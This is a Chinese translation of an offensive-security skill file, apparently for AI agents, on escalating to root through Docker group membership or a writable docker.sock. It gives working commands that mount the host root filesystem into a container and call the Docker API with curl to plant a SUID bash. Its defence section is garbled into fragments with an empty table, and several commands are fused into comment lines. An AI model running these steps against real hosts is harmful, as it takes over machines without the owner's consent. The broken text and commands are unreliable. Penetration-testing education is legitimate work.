---
name: docker-daemon-privesc
title: Docker Daemon 权限提升
description: 利用配置不当的 Docker 环境，重点聚焦于通过暴露的 Docker 守护进程套接字（`docker.sock`）或加入本地 `docker` 用户组，在主机系统上获取 root 权限。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [docker, privesc, local-privilege-escalation, container-escape, docker-sock, linux]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/privilege-escalation/docker-daemon-privesc/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Docker Daemon 权限提升

## 使用场景
- 在 Linux 本地权限提升阶段。
- 当你以非 root 用户获得 shell，而该用户是 `docker` 组成员时。
- 当你发现可写的 Docker 套接字（例如 `/var/run/docker.sock`）挂载在容器内或在主机上可访问时。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 已备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：枚举

```bash
# 概念：检查当前用户是否在 docker 组中，或套接字是否可写。 id
# 输出：uid=1000(user) gid=1000(user) groups=1000(user),999(docker)

# 检查套接字权限 ls -l /var/run/docker.sock
# 输出：srw-rw---- 1 root docker 0 Oct 26 10:00 /var/run/docker.sock
```

### 阶段 2：通过 Docker CLI 利用

如果 `docker` 命令可用：
```bash
# docker run -v /:/mnt --rm -it alpine chroot /mnt sh

# id
# 输出：uid=0(root) gid=0(root) groups=0(root)
```
*（说明：这会将主机的根文件系统 `/` 挂载到容器内的 `/mnt`，并让你进入容器内的 shell，但以 root 身份 chroot 到主机的文件系统）。*

### 阶段 3：通过 API 利用（Curl）

如果未安装 `docker` CLI 工具，但你可以写入套接字：
```bash
# curl -X POST -H "Content-Type: application/json" -d '{"Image":"alpine","Cmd":["/bin/sh","-c","chroot /mnt sh -c \"cp /bin/bash /mnt/tmp/bash && chmod +s /mnt/tmp/bash\""],"Binds":["/:/mnt"]}' --unix-socket /var/run/docker.sock http://localhost/containers/create

# 启动容器 curl -X POST --unix-socket /var/run/docker.sock http://localhost/containers/<CONTAINER_ID>/start

# 在主机上执行 SUID 二进制文件 tmp/bash -p
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[枚举 Docker ] --> B{在 Docker 组中 / 可访问套接字？ ]}
    B -->|是| C[是否存在 Docker CLI？ ]
    B -->|否| D[检查其他提权向量 ]
    C -->|是| E[运行挂载主机文件系统的容器 ]
    C -->|否| F[Curl 调用 Docker API ]
```

## 🔵 蓝队检测与防御
- **无根 Docker（Rootless Docker）**：**避免将用户加入 Docker 组**：**Docker 套接字审计日志**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Docker Daemon 提权 —— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- GTFOBins：[Docker](https://gtfobins.github.io/gtfobins/docker/)
- HackTricks：[Docker 权限提升](https://book.hacktricks.xyz/linux-hardening/privilege-escalation/docker-security)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/privilege-escalation/docker-daemon-privesc/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
